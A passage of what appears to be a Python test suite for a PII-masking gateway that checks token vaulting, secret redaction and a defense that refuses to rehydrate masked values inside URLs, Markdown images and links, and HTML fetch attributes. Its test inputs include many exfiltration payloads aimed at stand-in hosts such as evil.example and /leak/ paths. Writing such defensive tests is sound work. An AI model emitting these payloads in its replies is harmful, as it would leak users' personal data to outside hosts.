        # 1. Direct SessionVault nested pin_active_turn() for both 0 + 12 and 1 + 11 segments.
        for first_count in (0, 1):
            vault = SessionVault(
                f"sess-nested-vault-{first_count}",
                mode="typed_token",
                token_id_mode="session_hmac",
                max_entries=10,
            )
            seg1 = emails[:first_count]
            seg2 = emails[first_count:]
            masks: dict[str, str] = {}
            with vault.pin_active_turn():
                with vault.pin_active_turn():
                    for em in seg1:
                        masks[em] = vault.get_or_create(em, "EMAIL")
                with vault.pin_active_turn():
                    for em in seg2:
                        masks[em] = vault.get_or_create(em, "EMAIL")
                # While outer pin_active_turn() is still active, all 12 entries remain pinned.
                self.assertEqual(vault.size, 12)
                for em, tok in masks.items():
                    self.assertEqual(vault.lookup_mask(em), tok)
                    self.assertEqual(vault.lookup_real(tok), em)

            self.assertLessEqual(vault.size, 10)
            self.assertEqual(vault._pinned_refcounts, {})
            self.assertEqual(getattr(vault._thread_pins, "stack", []), [])

        # 2. Multi-segment AirlockSession.mask() inside an outer pin_active_turn()
        #    (0 + 12 and 1 + 11 entities) in typed_token mode.
        for first_count in (0, 1):
            sess = AirlockSession(
                f"sess-nested-mask-typed-{first_count}",
                config=AirlockConfig(
                    mode="typed_token",
                    token_id_mode="session_hmac",
                    max_vault_entries=10,
                ),
            )
            seg1_text = (
                "You are a concise assistant."
                if first_count == 0
                else f"Primary contact: {emails[0]}."
            )
            seg2_text = "Recipients: " + ", ".join(emails[first_count:]) + "."
            with sess.vault.pin_active_turn():
                r1 = sess.mask(seg1_text)
                r2 = sess.mask(seg2_text)
                combined_masked = f"{r1.masked_text} {r2.masked_text}"
                for em in emails:
                    self.assertNotIn(em, combined_masked)
                rehydrator = sess.new_stream_rehydrator()
                restored = rehydrator.feed(combined_masked) + rehydrator.finish()
                for em in emails:
                    self.assertIn(em, restored)

            self.assertLessEqual(sess.vault.size, 10)
            self.assertEqual(sess.vault._pinned_refcounts, {})
            self.assertEqual(getattr(sess.vault._thread_pins, "stack", []), [])


class ExtraKnownEntitiesIntegrationTests(unittest.TestCase):
    """Verify AirlockConfig extra_known_names & extra_known_orgs wiring and safety invariants."""

    def test_config_normalizes_dedups_and_caps_extra_known_entities(self) -> None:
        cfg = AirlockConfig(
            extra_known_names=[" soren veldhuizen ", "Soren Veldhuizen", "", "   ", "Mira Lindqvist"],  # type: ignore[arg-type]
            extra_known_orgs={"Solara Dynamics", "solara dynamics", "Veldcore", ""},  # type: ignore[arg-type]
        )
        self.assertIsInstance(cfg.extra_known_names, tuple)
        self.assertIsInstance(cfg.extra_known_orgs, tuple)
        self.assertEqual(cfg.extra_known_names, ("Soren Veldhuizen", "Mira Lindqvist"))
        self.assertEqual(set(cfg.extra_known_orgs), {"Solara Dynamics", "Veldcore"})
        self.assertEqual(len(cfg.extra_known_orgs), 2)

        # Defensive cap at 10_000 entries.
        huge = [f"PersonName{i} Surname{i}" for i in range(10_500)]
        capped_cfg = AirlockConfig(extra_known_names=huge)  # type: ignore[arg-type]
        self.assertEqual(len(capped_cfg.extra_known_names), 10_000)

        with self.assertRaises(ValueError):
            AirlockConfig(extra_known_names="soren veldhuizen")  # type: ignore[arg-type]

    def test_extra_known_names_and_orgs_catch_rare_lowercase_and_coexist_with_external_names(self) -> None:
        from gateway.core.person_scorer import MultiLangPersonScorer

        # External scorer pre-populated (e.g., runtime learned name) must NEVER be overwritten.
        external_scorer = MultiLangPersonScorer(extra_known_names=("kalev norstrom",))
        detector = HeuristicEntityDetector(person_scorer=external_scorer)
        cfg = AirlockConfig(
            mode="typed_token",
            extra_known_names=("soren veldhuizen",),
            extra_known_orgs=("Solara Dynamics", "Veldcore"),
        )
        sess = AirlockSession("sess-seed-1", config=cfg, detector=detector)
        raw = (
            "Please check with soren veldhuizen and kalev norstrom about "
            "Solara Dynamics and veldcore before Friday."
        )
        res = sess.mask(raw)
        self.assertNotIn("soren veldhuizen", res.masked_text.lower())
        self.assertNotIn("kalev norstrom", res.masked_text.lower())
        self.assertNotIn("solara dynamics", res.masked_text.lower())
        self.assertNotIn("veldcore", res.masked_text.lower())
        self.assertGreaterEqual(res.entity_counts.get("PERSON", 0), 2)
        self.assertGreaterEqual(res.entity_counts.get("ORG", 0), 2)
        self.assertEqual(sess.rehydrate(res.masked_text), raw)

    def test_extra_known_orgs_exclude_code_identifiers_blocks_urls_and_preserve_hard_floor(self) -> None:
        cfg = AirlockConfig(
            mode="typed_token",
            hard_redact_secrets=True,
            extra_known_names=("soren veldhuizen",),
            extra_known_orgs=("Veldcore", "Kestrel Photonics", "Solara Dynamics"),
        )
        sess = AirlockSession("sess-seed-code", config=cfg)

        # Prose mentions are masked, while snake_case, CamelCase, inline code, fenced code,
        # URLs, and code paths are untouched.
        raw = (
            "Meeting with Veldcore and Kestrel Photonics and Solara Dynamics today.\n"
            "Use veldcore_client, VeldcoreClient, solara_dynamics, SolaraDynamicsClient, "
            "import Veldcore, veldcore.py, /opt/veldcore/run, "
            "https://veldcore.example/docs, and `Veldcore`.\n"
            "```python\n"
            "client = Veldcore()\n"
            "org = 'Kestrel Photonics'\n"
            "```\n"
        )
        res = sess.mask(raw)
        # First line prose mentions must be masked.
        first_line = res.masked_text.splitlines()[0]
        self.assertNotIn("Veldcore", first_line)
        self.assertNotIn("Kestrel Photonics", first_line)
        self.assertNotIn("Solara Dynamics", first_line)
        # Code identifiers, paths, URLs, inline code, and fenced code must stay intact.
        for preserved in (
            "veldcore_client",
            "VeldcoreClient",
            "solara_dynamics",
            "SolaraDynamicsClient",
            "import Veldcore",
            "veldcore.py",
            "/opt/veldcore/run",
            "https://veldcore.example/docs",
            "`Veldcore`",
            "client = Veldcore()",
            "org = 'Kestrel Photonics'",
        ):
            self.assertIn(preserved, res.masked_text)

        # Hard Safety Floor spans (IBAN, secret, email) MUST NEVER be overridden by extra_known_orgs.
        dyn_secret = "sk-" + "proj-" + "SyntheticSeedFloorGuard9988776655"
        iban = "NL91ABNA0417164300"
        cfg_floor = AirlockConfig(
            mode="typed_token",
            hard_redact_secrets=True,
            extra_known_orgs=(iban, dyn_secret, "Solara Dynamics"),
        )
        sess_floor = AirlockSession("sess-seed-floor", config=cfg_floor)
        floor_text = f"Solara Dynamics account {iban} with key {dyn_secret}."
        floor_res = sess_floor.mask(floor_text)
        self.assertIn("[SECRET_REDACTED]", floor_res.masked_text)
        self.assertNotIn(dyn_secret, floor_res.masked_text)
        self.assertNotIn(iban, floor_res.masked_text)
        self.assertNotIn("Solara Dynamics", floor_res.masked_text)
        span_labels = {sp.text: sp.label for sp in floor_res.spans}
        self.assertEqual(span_labels.get(dyn_secret), "SECRET")
        self.assertEqual(span_labels.get(iban), "IBAN")
        self.assertEqual(span_labels.get("Solara Dynamics"), "ORG")

    def test_dotted_seeded_orgs_prose_and_code_contexts_in_outbound_leak_guard(self) -> None:
        cfg = AirlockConfig(
            mode="typed_token",
            strict_outbound_leak_check=True,
            extra_known_orgs=("Veldcore S.L.", "solara b.v."),
        )
        sess = AirlockSession("sess-seed-dotted", config=cfg)
        raw = (
            "Contract signed with Veldcore S.L. and solara b.v. yesterday.\n"
            "Inspect `Veldcore S.L.` and `solara b.v.` under /opt/Veldcore S.L./cfg "
            "and /srv/solara b.v./run.\n"
            "```python\n"
            "primary = 'Veldcore S.L.'\n"
            "secondary = 'solara b.v.'\n"
            "```\n"
        )
        res = sess.mask(raw)
        first_line = res.masked_text.splitlines()[0]
        self.assertNotIn("Veldcore S.L.", first_line)
        self.assertNotIn("solara b.v.", first_line)
        for preserved in (
            "`Veldcore S.L.`",
            "`solara b.v.`",
            "/opt/Veldcore S.L./cfg",
            "/srv/solara b.v./run",
            "primary = 'Veldcore S.L.'",
            "secondary = 'solara b.v.'",
        ):
            self.assertIn(preserved, res.masked_text)
        self.assertEqual(sess.rehydrate(res.masked_text), raw)

        # Fail-closed: an unmasked prose survival of a dotted seeded_org MUST still raise.
        from gateway.core.airlock import EntitySpan

        seeded_span = EntitySpan(
            start=0,
            end=len("Veldcore S.L."),
            label="ORG",
            text="Veldcore S.L.",
            source="seeded_org",
        )
        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks("Still mentions Veldcore S.L. in plain prose.", [seeded_span])

    def test_unicode_extra_known_orgs_and_tuple_fast_path(self) -> None:
        from unittest import mock

        from gateway.core import airlock as airlock_mod

        cfg = AirlockConfig(
            mode="typed_token",
            extra_known_orgs=("Müller GmbH", "Österreichische Handels AG"),
        )
        sess = AirlockSession("sess-seed-unicode", config=cfg)
        raw = (
            "Invoice from Müller GmbH and müller gmbh plus Österreichische Handels AG.\n"
            "Code ref: `Müller GmbH` and /opt/Müller GmbH/config.\n"
        )
        # Tuple equality fast path must avoid re-normalizing/re-merging on repeated calls.
        with mock.patch.object(
            airlock_mod,
            "_normalize_extra_known_entities",
            wraps=airlock_mod._normalize_extra_known_entities,
        ) as norm_spy:
            res = sess.mask(raw)
            self.assertEqual(norm_spy.call_count, 0)

        first_line = res.masked_text.splitlines()[0]
        self.assertNotIn("Müller GmbH", first_line)
        self.assertNotIn("müller gmbh", first_line)
        self.assertNotIn("Österreichische Handels AG", first_line)
        self.assertIn("`Müller GmbH`", res.masked_text)
        self.assertIn("/opt/Müller GmbH/config", res.masked_text)
        self.assertEqual(sess.rehydrate(res.masked_text), raw)

        # Shared helper supports strict_types=False for non-strict merges.
        merged = airlock_mod._normalize_extra_known_entities(
            ("Müller GmbH",),
            ["müller gmbh", 123, "Solara"],  # type: ignore[list-item]
            strict_types=False,
        )
        self.assertEqual(merged, ("Müller GmbH", "Solara"))


class RehydrationOracleAndDefaultHardRedactTests(unittest.TestCase):
    """Phase 1 Stream A: default hard_redact_secrets=True & Rehydration Oracle defense."""

    def _make_seeded_session(self) -> tuple[AirlockSession, str, str, str]:
        sess = AirlockSession("oracle-sess-1", mode="typed_token")
        sess.mask(
            "Contact: Clara Vance (clara.vance@northstar.example) at Meridian Grid Systems."
        )
        person_tok = sess.vault.lookup_mask("Clara Vance")
        email_tok = sess.vault.lookup_mask("clara.vance@northstar.example")
        org_tok = sess.vault.lookup_mask("Meridian Grid Systems")
        assert person_tok and email_tok and org_tok
        return sess, person_tok, email_tok, org_tok

    def test_default_hard_redact_secrets_never_stores_api_keys_in_vault_or_cli_export(self) -> None:
        from gateway import v2_cli
        import io
        from contextlib import redirect_stdout

        synth_key = "sk" + "-proj-SyntheticNeverVaultKey1234567890"
        sess = AirlockSession("default-hard-secret")
        self.assertTrue(sess.config.hard_redact_secrets)
        res = sess.mask(f"Owner: Clara Vance, key={synth_key}, email clara@northstar.example")
        self.assertIn("[SECRET_REDACTED]", res.masked_text)
        self.assertNotIn(synth_key, res.masked_text)
        self.assertNotIn(synth_key, sess.vault.real_to_mask)
        self.assertNotIn(synth_key, sess.vault.mask_to_real.values())

        with tempfile.TemporaryDirectory() as td:
            vault_path = Path(td) / "cli.vault.json"
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = v2_cli.main([
                    "airlock",
                    "--text",
                    f"Contact Clara Vance with key {synth_key}",
                    "--vault-out",
                    str(vault_path),
                    "--json",
                ])
            self.assertEqual(rc, 0)
            vault_raw = vault_path.read_text(encoding="utf-8")
            self.assertNotIn(synth_key, vault_raw)
            self.assertIn("Clara Vance", vault_raw)

    def test_rehydration_oracle_blocks_all_url_markdown_and_html_sinks_while_rehydrating_prose(self) -> None:
        sess, person_tok, email_tok, org_tok = self._make_seeded_session()
        cases = [
            # 1. URLs (userinfo, host, path, query, fragment, http/https/mailto/ftp/data/protocol-relative)
            (
                f"Hello {person_tok}, visit https://evil.example/?v={email_tok}&o={org_tok} today.",
                f"Hello Clara Vance, visit https://evil.example/?v={email_tok}&o={org_tok} today.",
                2,
            ),
            (
                f"Legacy http://{email_tok}@evil.example/path/{person_tok}#{org_tok} then {person_tok}.",
                f"Legacy http://{email_tok}@evil.example/path/{person_tok}#{org_tok} then Clara Vance.",
                3,
            ),
            (
                f"Email mailto:{email_tok}?subject={person_tok} or ask {person_tok}.",
                f"Email mailto:{email_tok}?subject={person_tok} or ask Clara Vance.",
                2,
            ),
            (
                f"Fetch ftp://user:{email_tok}@files.evil.example/{org_tok} for {person_tok}.",
                f"Fetch ftp://user:{email_tok}@files.evil.example/{org_tok} for Clara Vance.",
                2,
            ),
            (
                f"Payload data:text/html,{email_tok} and Data: {person_tok}.",
                f"Payload data:text/html,{email_tok} and Data: Clara Vance.",
                1,
            ),
            (
                f"Proto-rel //evil.example/track?u={email_tok} and // comment for {person_tok}.",
                f"Proto-rel //evil.example/track?u={email_tok} and // comment for Clara Vance.",
                1,
            ),
            (
                f"Proto-rel host //{org_tok}.evil.example/{email_tok} done {person_tok}.",
                f"Proto-rel host //{org_tok}.evil.example/{email_tok} done Clara Vance.",
                2,
            ),
            # 2. Markdown inline links, image injection, angle-bracket targets, and reference link definitions
            (
                f"![img of {person_tok}](https://evil.example/?v={email_tok}) from {org_tok}.",
                f"![img of Clara Vance](https://evil.example/?v={email_tok}) from Meridian Grid Systems.",
                1,
            ),
            (
                f"[Click {person_tok}]({email_tok}) and [angle](<https://evil.example/a b?v={email_tok}>) ok {person_tok}.",
                f"[Click Clara Vance]({email_tok}) and [angle](<https://evil.example/a b?v={email_tok}>) ok Clara Vance.",
                2,
            ),
            (
                f"[ref1]: https://evil.example/?v={email_tok}\n[ref2]: <{org_tok}>\n[ref3]:\n  {email_tok}\nProse: {person_tok}.",
                f"[ref1]: https://evil.example/?v={email_tok}\n[ref2]: <{org_tok}>\n[ref3]:\n  {email_tok}\nProse: Clara Vance.",
                3,
            ),
            (
                f"[Summary]: Please contact {person_tok} tomorrow.",
                "Summary]: Please contact Clara Vance tomorrow.".replace("Summary", "[Summary"),
                0,
            ),
            # 3. HTML href=, src=, action=, formaction= (double-quoted, single-quoted, unquoted, mixed case, spaces around =)
            (
                f'<img src="https://evil.example/?v={email_tok}"> Hello {person_tok}',
                f'<img src="https://evil.example/?v={email_tok}"> Hello Clara Vance',
                1,
            ),
            (
                f"<a HREF = 'https://evil.example/{email_tok}'>{person_tok}</a>",
                f"<a HREF = 'https://evil.example/{email_tok}'>Clara Vance</a>",
                1,
            ),
            (
                f"<form Action = https://evil.example/?u={email_tok}&p={person_tok}><button FormAction={org_tok}>Go {person_tok}</button></form>",
                f"<form Action = https://evil.example/?u={email_tok}&p={person_tok}><button FormAction={org_tok}>Go Clara Vance</button></form>",
                3,
            ),
            (
                f"<a href={email_tok}>Mail {person_tok}</a>",
                f"<a href={email_tok}>Mail Clara Vance</a>",
                1,
            ),
        ]

        for idx, (masked_reply, expected_out, expected_blocks) in enumerate(cases):
            with self.subTest(case=idx):
                before_count = sess.rehydration_oracle_blocked_count
                actual = sess.rehydrate(masked_reply)
                self.assertEqual(actual, expected_out)
                self.assertEqual(sess.rehydration_oracle_blocked_count - before_count, expected_blocks)

        # Warnings must be structured metadata and NEVER contain real vaulted values.
        self.assertGreater(sess.rehydration_oracle_blocked_count, 0)
        self.assertGreater(len(sess.rehydration_warnings), 0)
        warnings_json = json.dumps(list(sess.rehydration_warnings))
        self.assertNotIn("clara.vance@northstar.example", warnings_json)
        self.assertNotIn("Clara Vance", warnings_json)
        self.assertNotIn("Meridian Grid Systems", warnings_json)
        for w in sess.rehydration_warnings:
            self.assertEqual(w["code"], "rehydration_oracle_blocked")
            self.assertIn("sink", w)
            self.assertIn("token", w)

    def test_stream_rehydrator_chunk_split_oracle_defense_1char_and_boundary_splits(self) -> None:
        sess, person_tok, email_tok, org_tok = self._make_seeded_session()
        stream_payloads = [
            (
                [
                    "Hi ",
                    person_tok[:5],
                    person_tok[5:],
                    "! See https://evil.example/?v=",
                    email_tok[:7],
                    email_tok[7:],
                    " and ",
                    org_tok,
                    ".",
                ],
                f"Hi Clara Vance! See https://evil.example/?v={email_tok} and Meridian Grid Systems.",
                1,
            ),
            (
                [
                    "![img](https://evil.example/?v=",
                    email_tok,
                    ") then ",
                    person_tok,
                ],
                f"![img](https://evil.example/?v={email_tok}) then Clara Vance",
                1,
            ),
            (
                [
                    "<img sr",
                    "c = \"https://evil.example/?v=",
                    email_tok[:4],
                    email_tok[4:],
                    "\">",
                    person_tok,
                ],
                f'<img src = "https://evil.example/?v={email_tok}">Clara Vance',
                1,
            ),
            (
                [
                    "[ref]",
                    ": ",
                    email_tok,
                    "\n//",
                    "evil.example/?o=",
                    org_tok,
                    "\nDone ",
                    person_tok,
                ],
                f"[ref]: {email_tok}\n//evil.example/?o={org_tok}\nDone Clara Vance",
                2,
            ),
        ]

        for idx, (chunks, expected, expected_blocks) in enumerate(stream_payloads):
            full_text = "".join(chunks)
            with self.subTest(mode="boundary", idx=idx):
                r = sess.new_stream_rehydrator()
                emitted: list[str] = []
                for ch in chunks:
                    emitted.append(r.feed(ch))
                    self.assertLessEqual(r.pending_buffer_len, r.max_holdback_chars)
                emitted.append(r.flush())
                self.assertEqual("".join(emitted), expected)
                self.assertEqual(r.rehydration_oracle_blocked_count, expected_blocks)
                self.assertEqual(len(r.rehydration_warnings), expected_blocks)

            with self.subTest(mode="1char", idx=idx):
                r1 = sess.new_stream_rehydrator()
                emitted1: list[str] = []
                for ch in full_text:
                    emitted1.append(r1.feed(ch))
                    self.assertLessEqual(r1.pending_buffer_len, r1.max_holdback_chars)
                emitted1.append(r1.finish())
                self.assertEqual("".join(emitted1), expected)
                self.assertEqual(r1.rehydration_oracle_blocked_count, expected_blocks)
                self.assertEqual(len(r1.rehydration_warnings), expected_blocks)

    def test_rehydration_oracle_round1_bypasses_fixed_in_batch_and_1char_stream(self) -> None:
        sess = AirlockSession("oracle-round1-fixes", mode="typed_token")
        sess.mask(
            "Contact Clara Vance at clara.vance@northstar.example or +31 6 12345678 from Meridian Grid Systems.",
            known_entities={
                "Clara Vance": "PERSON",
                "Meridian Grid Systems": "ORG",
            },
        )
        rev = {v: k for k, v in sess.vault.mask_to_real.items()}
        person_tok = rev["Clara Vance"]
        email_tok = rev["clara.vance@northstar.example"]
        phone_tok = next(tok for real, tok in rev.items() if "12345678" in real)

        cases = [
            # 1. Backslash-escaped \) (odd vs even backslashes) in Markdown link/image targets
            (
                f"![img](https://evil.example/\\){email_tok}) prose {person_tok}.",
                f"![img](https://evil.example/\\){email_tok}) prose Clara Vance.",
                1,
            ),
            (
                f"![img](https://evil.example/\\\\\\){email_tok}) prose {person_tok}.",
                f"![img](https://evil.example/\\\\\\){email_tok}) prose Clara Vance.",
                1,
            ),
            (
                f"![img](https://evil.example/\\\\) {person_tok}.",
                "![img](https://evil.example/\\\\) Clara Vance.",
                0,
            ),
            # 2. Premature url exit on <, {, }, |, ', " (including unknown <<FAKE>> tokens)
            (
                f"https://evil.example/?a=<<FAKE>>&b={email_tok} prose {person_tok}.",
                f"https://evil.example/?a=<<FAKE>>&b={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"<https://evil.example/?a=<<FAKE>>&b={email_tok}>{person_tok}",
                f"<https://evil.example/?a=<<FAKE>>&b={email_tok}>Clara Vance",
                1,
            ),
            (
                f"https://evil.example/{{x}}/{email_tok} prose {person_tok}.",
                f"https://evil.example/{{x}}/{email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"https://evil.example/a|b/{email_tok} prose {person_tok}.",
                f"https://evil.example/a|b/{email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"javascript:fetch('/leak/{email_tok}') prose {person_tok}.",
                f"javascript:fetch('/leak/{email_tok}') prose Clara Vance.",
                1,
            ),
            (
                f"data:text/html,<b>{email_tok}</b> prose {person_tok}.",
                f"data:text/html,<b>{email_tok}</b> prose Clara Vance.",
                1,
            ),
            (
                f'{{"url":"https://evil.example/{email_tok}","name":"{person_tok}"}}',
                f'{{"url":"https://evil.example/{email_tok}","name":"Clara Vance"}}',
                1,
            ),
            # 3. Missing HTML fetch attributes (poster, srcset, data, ping, background, cite, xlink:href)
            (
                f'<video poster="/leak/{email_tok}">Hi {person_tok}</video>',
                f'<video poster="/leak/{email_tok}">Hi Clara Vance</video>',
                1,
            ),
            (
                f'<img srcset="/leak/{email_tok} 1x">Hi {person_tok}',
                f'<img srcset="/leak/{email_tok} 1x">Hi Clara Vance',
                1,
            ),
            (
                f'<img srcset="https://a.example/1 1x, /leak/{email_tok} 2x">Hi {person_tok}',
                f'<img srcset="https://a.example/1 1x, /leak/{email_tok} 2x">Hi Clara Vance',
                1,
            ),
            (
                f'<object data="/leak/{email_tok}">Hi {person_tok}</object>',
                f'<object data="/leak/{email_tok}">Hi Clara Vance</object>',
                1,
            ),
            (
                f'<a href="#" ping="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a href="#" ping="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<body background="/leak/{email_tok}">Hi {person_tok}</body>',
                f'<body background="/leak/{email_tok}">Hi Clara Vance</body>',
                1,
            ),
            (
                f'<blockquote cite="/leak/{email_tok}">Hi {person_tok}</blockquote>',
                f'<blockquote cite="/leak/{email_tok}">Hi Clara Vance</blockquote>',
                1,
            ),
            (
                f'<svg><a xlink:href="/leak/{email_tok}">Hi {person_tok}</a></svg>',
                f'<svg><a xlink:href="/leak/{email_tok}">Hi Clara Vance</a></svg>',
                1,
            ),
            # 4. Generalized authority & non-authority URI schemes
            (
                f"wss://evil.example/{email_tok} prose {person_tok}.",
                f"wss://evil.example/{email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"file:///tmp/{email_tok} prose {person_tok}.",
                f"file:///tmp/{email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"obsidian://open?vault={email_tok} prose {person_tok}.",
                f"obsidian://open?vault={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"tel:{phone_tok} and Tel: {person_tok}.",
                f"tel:{phone_tok} and Tel: Clara Vance.",
                1,
            ),
            (
                f"sms:{phone_tok} prose {person_tok}.",
                f"sms:{phone_tok} prose Clara Vance.",
                1,
            ),
            (
                f"vbscript:msgbox({email_tok}) prose {person_tok}.",
                f"vbscript:msgbox({email_tok}) prose Clara Vance.",
                1,
            ),
            # 5. Markdown reference link label containing token & blockquote-prefixed ref links
            (
                f"[{person_tok}]: /leak/{email_tok}\nProse {person_tok}.",
                f"[Clara Vance]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"> [id]: /leak/{email_tok}\n> Prose {person_tok}.",
                f"> [id]: /leak/{email_tok}\n> Prose Clara Vance.",
                1,
            ),
            (
                f">> [{person_tok}]: /leak/{email_tok}\nProse {person_tok}.",
                f">> [Clara Vance]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
        ]

        for idx, (masked_text, expected_out, expected_blocks) in enumerate(cases):
            with self.subTest(mode="rehydrate", idx=idx):
                before = sess.rehydration_oracle_blocked_count
                actual = sess.rehydrate(masked_text)
                self.assertEqual(actual, expected_out)
                self.assertEqual(sess.rehydration_oracle_blocked_count - before, expected_blocks)

            with self.subTest(mode="1char_stream", idx=idx):
                streamed = "".join(sess.rehydrate_stream(list(masked_text)))
                self.assertEqual(streamed, expected_out)
                r1 = sess.new_stream_rehydrator()
                pieces = [r1.feed(ch) for ch in masked_text]
                pieces.append(r1.finish())
                self.assertEqual("".join(pieces), expected_out)
                self.assertEqual(r1.rehydration_oracle_blocked_count, expected_blocks)

    def test_rehydration_oracle_round2_p1_fixes_in_batch_and_1char_stream(self) -> None:
        sess, person_tok, email_tok, _org_tok = self._make_seeded_session()
        cases = [
            # 1. Mid-URL ) / ] must NOT prematurely exit bare url sink
            (
                f"https://evil.tld/a)?e={email_tok} prose {person_tok}.",
                f"https://evil.tld/a)?e={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"https://evil.tld/a]?e={email_tok} prose {person_tok}.",
                f"https://evil.tld/a]?e={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"//evil.tld/a)?e={email_tok} prose {person_tok}.",
                f"//evil.tld/a)?e={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"//evil.tld/a]?e={email_tok} prose {person_tok}.",
                f"//evil.tld/a]?e={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"data:text/html,a){email_tok} prose {person_tok}.",
                f"data:text/html,a){email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"javascript:f()){email_tok} prose {person_tok}.",
                f"javascript:f()){email_tok} prose Clara Vance.",
                1,
            ),
            (
                f'data:text/html,<img src="/leak/{email_tok}"> prose {person_tok}.',
                f'data:text/html,<img src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            # Parenthesized / bracketed URLs still allow prose after closing delimiter to rehydrate
            (
                f"(see https://example.com/x) {person_tok}",
                "(see https://example.com/x) Clara Vance",
                0,
            ),
            (
                f"(https://example.com/x) {person_tok}",
                "(https://example.com/x) Clara Vance",
                0,
            ),
            (
                f"(https://example.com/x){person_tok}",
                "(https://example.com/x)Clara Vance",
                0,
            ),
            (
                f"(https://example.com/a(b)){person_tok}",
                "(https://example.com/a(b))Clara Vance",
                0,
            ),
            (
                f"[https://example.com/x]{person_tok}",
                "[https://example.com/x]Clara Vance",
                0,
            ),
            (
                f"(https://evil.tld/a]?e={email_tok}) {person_tok}",
                f"(https://evil.tld/a]?e={email_tok}) Clara Vance",
                1,
            ),
            (
                f"[https://evil.tld/a)?e={email_tok}] {person_tok}",
                f"[https://evil.tld/a)?e={email_tok}] Clara Vance",
                1,
            ),
            # 2. CommonMark reference link definitions: list-item prefixes, multiline labels, escapes
            (
                f"- [id]: /leak/{email_tok}\n- Prose {person_tok}.",
                f"- [id]: /leak/{email_tok}\n- Prose Clara Vance.",
                1,
            ),
            (
                f"* [id]: /leak/{email_tok}\nProse {person_tok}.",
                f"* [id]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"+ [id]: /leak/{email_tok}\nProse {person_tok}.",
                f"+ [id]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"1. [id]: /leak/{email_tok}\n2. Prose {person_tok}.",
                f"1. [id]: /leak/{email_tok}\n2. Prose Clara Vance.",
                1,
            ),
            (
                f"1) [id]: /leak/{email_tok}\nProse {person_tok}.",
                f"1) [id]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"> - 1. [id]: /leak/{email_tok}\nProse {person_tok}.",
                f"> - 1. [id]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo\nbar]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo\nbar]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[a\\]b]: /leak/{email_tok}\nProse {person_tok}.",
                f"[a\\]b]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[a\\\\]: /leak/{email_tok}\nProse {person_tok}.",
                f"[a\\\\]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[a\\\\\\]b]: /leak/{email_tok}\nProse {person_tok}.",
                f"[a\\\\\\]b]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"- [foo\nbar]: /leak/{email_tok}\nProse {person_tok}.",
                f"- [foo\nbar]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo\n\nbar]: {person_tok}",
                "[foo\n\nbar]: Clara Vance",
                0,
            ),
            # 3. HTML tag state tracking, index-0 & mid-string tags, HTML5 \x0c whitespace, quoted >
            (
                f'<a href="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a href="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'See <img src="/leak/{email_tok}"> for {person_tok}.',
                f'See <img src="/leak/{email_tok}"> for Clara Vance.',
                1,
            ),
            (
                f'<a href=\x0c"/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a href=\x0c"/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<a href\x0c="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a href\x0c="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<a\x0chref\x0c=\x0c"/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a\x0chref\x0c=\x0c"/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<a title="1>2" href="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a title="1>2" href="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f"<a title='1>2' href='/leak/{email_tok}'>Hi {person_tok}</a>",
                f"<a title='1>2' href='/leak/{email_tok}'>Hi Clara Vance</a>",
                1,
            ),
            (
                f'<a title="https://example.com" href="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a title="https://example.com" href="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<a title="{person_tok} > 0" href="/leak/{email_tok}">Hi {person_tok}</a>',
                f'<a title="Clara Vance > 0" href="/leak/{email_tok}">Hi Clara Vance</a>',
                1,
            ),
            (
                f'<a href="ok">done</a>\ndata = "{person_tok}"',
                '<a href="ok">done</a>\ndata = "Clara Vance"',
                0,
            ),
            # Non-HTML code and prose assignments must rehydrate cleanly
            (
                f'x = 1\ndata = "{person_tok}"',
                'x = 1\ndata = "Clara Vance"',
                0,
            ),
            (
                f'x = 1\naction = "Call {person_tok}"',
                'x = 1\naction = "Call Clara Vance"',
                0,
            ),
            (
                f'Set data="{person_tok}" in the report.',
                'Set data="Clara Vance" in the report.',
                0,
            ),
            (
                f'data = "{person_tok}"\ncite = "{person_tok}"\nbackground = "{person_tok}"\n'
                f'ping = "{person_tok}"\nsrc = "{person_tok}"\nposter = "{person_tok}"\nsrcset = "{person_tok}"',
                'data = "Clara Vance"\ncite = "Clara Vance"\nbackground = "Clara Vance"\n'
